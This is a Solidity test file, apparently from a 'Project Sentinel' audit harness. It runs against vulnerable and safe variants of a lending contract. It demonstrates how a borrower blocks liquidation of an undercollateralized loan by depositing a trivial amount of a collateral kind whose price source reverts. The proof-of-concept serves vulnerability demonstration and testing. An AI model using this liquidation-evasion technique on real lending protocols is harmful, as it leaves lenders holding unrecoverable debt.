// SPDX-License-Identifier: MIT
// Project Sentinel demonstration test. The same file runs against the vulnerable and the safe variant.
// test_preconditions must pass in both. test_claim passes only if the weakness is shown.
pragma solidity 0.8.30;

import {IPriceSource, LoanBook} from "../src/LoanBook.sol";

contract PriceSource is IPriceSource {
    uint256 private value;

    constructor(uint256 first) {
        value = first;
    }

    function set(uint256 next) external {
        value = next;
    }

    function price() external view returns (uint256) {
        require(value > 0, "no price");
        return value;
    }
}

contract Borrower {
    LoanBook private immutable BOOK;

    constructor(LoanBook book) {
        BOOK = book;
    }

    function deposit(uint256 kind, uint256 amount) external {
        BOOK.deposit(kind, amount);
    }

    function borrow(uint256 amount) external {
        BOOK.borrow(amount);
    }
}

contract ClaimTest {
    uint256 private constant GOOD = 0;
    uint256 private constant SILENT = 1; // accepted as collateral, but its price source fails

    LoanBook private book;
    PriceSource private good;
    Borrower private honest;
    Borrower private evader;

    /// Two equal loans: 1 unit worth 1,500 as collateral, 800 borrowed, at most 900 allowed.
    function setUp() public {
        book = new LoanBook();
        good = new PriceSource(1_500 ether);
        book.addKind(good, 0.6 ether);
        book.addKind(new PriceSource(0), 0.2 ether);
        honest = new Borrower(book);
        evader = new Borrower(book);
        honest.deposit(GOOD, 1 ether);
        honest.borrow(800 ether);
        evader.deposit(GOOD, 1 ether);
        evader.borrow(800 ether);
    }

    function test_preconditions() public {
        require(!liquidated(honest), "a covered loan is safe");
        evader.deposit(SILENT, 1);
        good.set(700 ether);
        require(liquidated(honest), "a loan that is not covered can be liquidated");
        // The owner's way out: a kind without weight is not asked for its price.
        book.setWeight(SILENT, 0);
        require(liquidated(evader), "without the silent kind the second loan can be liquidated too");
    }

    function test_claim() public {
        evader.deposit(SILENT, 1); // the smallest amount there is, worth nothing
        good.set(700 ether); // the collateral is now worth less than the 800 that were lent
        require(liquidated(honest), "the same loan without the silent kind can be liquidated");
        require(!liquidated(evader) && book.debt(address(evader)) == 800 ether, "SENTINEL_CLAIM_NOT_SHOWN");
    }

    function liquidated(Borrower borrower) private returns (bool) {
        try book.liquidate(address(borrower), GOOD) {
            return true;
        } catch {
            return false;
        }
    }
}
